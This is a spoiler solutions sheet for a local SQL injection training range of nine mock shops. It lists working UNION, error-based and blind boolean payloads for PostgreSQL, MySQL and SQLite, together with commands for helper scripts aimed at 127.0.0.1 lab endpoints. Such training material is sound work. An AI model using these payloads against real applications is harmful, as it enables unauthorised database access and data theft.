# Solutions — SQL injection range

Spoilers. Try the shops first — each has an in-page **Hints** button. Base URL: `http://127.0.0.1:8000`.
Flags are neutral on purpose (they don't reveal the engine or the technique).
Flags are random for every new container, so they're not listed here: each lab says where its flag comes from.

| # | Shop | Engine | Technique | Param | Flag in |
|---|------|--------|-----------|-------|------|
| 1 | FreshMart (supermarket) | PostgreSQL | UNION       | `q`      | `secret` table |
| 2 | CinePlex (cinema)       | PostgreSQL | error-based | `q`      | `secret` table |
| 3 | GoalZone (football)     | PostgreSQL | blind       | `handle` | `secret` table |
| 4 | Pageturner (bookshop)   | MySQL      | UNION       | `q`      | `secret` table |
| 5 | MediCart (pharmacy)     | MySQL      | error-based | `q`      | `secret` table |
| 6 | SkyHop (airline)        | MySQL      | blind       | `code`   | `secret` table |
| 7 | SlicePoint (pizzeria)   | SQLite     | UNION       | `q`      | `secret` table |
| 8 | WaxWorks (record store) | SQLite     | error-based | `q`      | `secret` table |
| 9 | Pixel Palace (arcade)   | SQLite     | blind       | `tag`    | `secret` table |

Every shop injects into `WHERE name = '<input>'` (union/error) or `WHERE username = '<input>'` (blind),
built by string concatenation. The injectable endpoint the scripts target is `/labs/<shop>/api?<param>=`.

---

## UNION — FreshMart · Pageturner · SlicePoint
Three visible columns (id, name, price). The same payload works on all three engines:
```
' UNION SELECT 1,flag,'x' FROM secret-- -
```
Script (swap the engine/shop):
```bash
python3 scripts/sqli_union_multi.py --engine postgres \
  --url 'http://127.0.0.1:8000/labs/freshmart/api?q=*' --cols 3 --vis 2 --table secret --dumpcols flag
# --engine mysql  … /labs/bookstore/…
# --engine sqlite … /labs/slicepoint/…
```

## error-based — one trick per engine
The app reflects the database error, so leak the flag inside it.
```
# CinePlex  (PostgreSQL) — cast text to int
' AND 1=CAST((SELECT flag FROM secret) AS int)-- -

# MediCart  (MySQL) — extractvalue XPATH error (OR so the subquery runs)
' OR extractvalue(1,concat(0x7e,(SELECT flag FROM secret)))-- -

# WaxWorks  (SQLite) — bad JSON path (OR so it is evaluated)
' OR json_extract('{}',(SELECT flag FROM secret))-- -
```
Script:
```bash
python3 scripts/sqli_error_multi.py --engine postgres \
  --url 'http://127.0.0.1:8000/labs/cineplex/api?q=*' --table secret --dumpcols flag
# --engine mysql  … /labs/pharmacy/…
# --engine sqlite … /labs/waxworks/…
```

## blind — GoalZone · SkyHop · Pixel Palace
Only a true/false word leaks. Build a boolean oracle:
```
' OR (SELECT substr(flag,1,1) FROM secret)='F        # true  -> the "true" word
' OR (SELECT substr(flag,1,1) FROM secret)='Z        # false -> the "false" word
```
Script (the `--false-mark` is the shop's "false" word):
```bash
# GoalZone (PG)   — words: taken / available
python3 scripts/sqli_boolean.py --engine postgres \
  --url 'http://127.0.0.1:8000/labs/goalzone/api?handle=*' --false-mark 'available' --expr "(SELECT flag FROM secret)"
# SkyHop (MySQL)  — words: valid / unknown   -> ?code=*   --false-mark 'unknown'
# Pixel Palace (SQLite) — words: taken / available -> ?tag=*  --false-mark 'available'
```
